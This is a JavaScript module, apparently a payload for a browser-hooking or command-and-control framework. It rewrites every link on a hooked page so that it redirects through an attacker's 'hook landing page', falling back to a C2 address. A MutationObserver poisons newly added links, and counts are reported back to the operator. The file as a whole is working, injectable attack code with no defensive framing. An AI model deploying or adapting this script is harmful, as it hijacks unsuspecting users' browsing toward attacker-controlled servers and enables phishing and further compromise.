// Rewrite page links to redirect through hook landing page
(async function(args, report) {
  var redirectUrl = (args && args.redirect_url) || '';
  var selector = (args && args.selector) || 'a[href]';
  var excludePatterns = (args && args.exclude) || [];
  var active = true;
  var poisonedCount = 0;
  var processedLinks = new WeakSet();

  if (!redirectUrl) {
    redirectUrl = (window._$c && window._$c.c2) || window.location.origin;
  }

  function shouldPoison(href) {
    if (!href) return false;
    if (href.indexOf('javascript:') === 0) return false;
    if (href.indexOf('#') === 0) return false;
    if (href === '') return false;
    if (href.indexOf(redirectUrl) !== -1) return false;
    for (var i = 0; i < excludePatterns.length; i++) {
      if (href.indexOf(excludePatterns[i]) !== -1) return false;
    }
    return true;
  }

  function poisonLink(link) {
    if (!active) return false;
    if (processedLinks.has(link)) return false;

    var href = link.getAttribute('href');
    if (!shouldPoison(href)) return false;

    var separator = redirectUrl.indexOf('?') !== -1 ? '&' : '?';
    var newHref = redirectUrl + separator + 'target=' + encodeURIComponent(href);

    link.setAttribute('href', newHref);
    link.setAttribute('data-original', href);
    processedLinks.add(link);
    return true;
  }

  function processLinks(root) {
    if (!active) return 0;
    var links = (root || document).querySelectorAll(selector);
    var count = 0;
    for (var i = 0; i < links.length; i++) {
      if (poisonLink(links[i])) count++;
    }
    return count;
  }

  var initialCount = processLinks(document);
  poisonedCount += initialCount;

  report({
    type: 'initial_scan',
    poisoned: initialCount,
    total: poisonedCount,
    url: window.location.href,
    timestamp: Date.now()
  });

  var observer = new MutationObserver(function(mutations) {
    if (!active) return;
    var batchCount = 0;

    for (var i = 0; i < mutations.length; i++) {
      var mutation = mutations[i];

      if (mutation.type === 'childList') {
        for (var j = 0; j < mutation.addedNodes.length; j++) {
          var node = mutation.addedNodes[j];
          if (node.nodeType !== 1) continue;

          if (node.tagName === 'A' && node.hasAttribute('href')) {
            if (poisonLink(node)) batchCount++;
          }

          if (node.querySelectorAll) {
            var nested = node.querySelectorAll(selector);
            for (var k = 0; k < nested.length; k++) {
              if (poisonLink(nested[k])) batchCount++;
            }
          }
        }
      }

      if (mutation.type === 'attributes' && mutation.attributeName === 'href') {
        var target = mutation.target;
        if (target.tagName === 'A' && !processedLinks.has(target)) {
          if (poisonLink(target)) batchCount++;
        }
      }
    }

    if (batchCount > 0) {
      poisonedCount += batchCount;
      report({
        type: 'new_links',
        poisoned: batchCount,
        total: poisonedCount,
        url: window.location.href,
        timestamp: Date.now()
      });
    }
  });

  observer.observe(document.documentElement, {
    childList: true,
    subtree: true,
    attributes: true,
    attributeFilter: ['href']
  });

  return {
    persistent: true,
    stop: function() {
      active = false;
      observer.disconnect();
      var restored = document.querySelectorAll('[data-original]');
      for (var i = 0; i < restored.length; i++) {
        restored[i].setAttribute('href', restored[i].getAttribute('data-original'));
        restored[i].removeAttribute('data-original');
      }
      return {
        total_poisoned: poisonedCount,
        restored: restored.length,
        url: window.location.href
      };
    }
  };
})
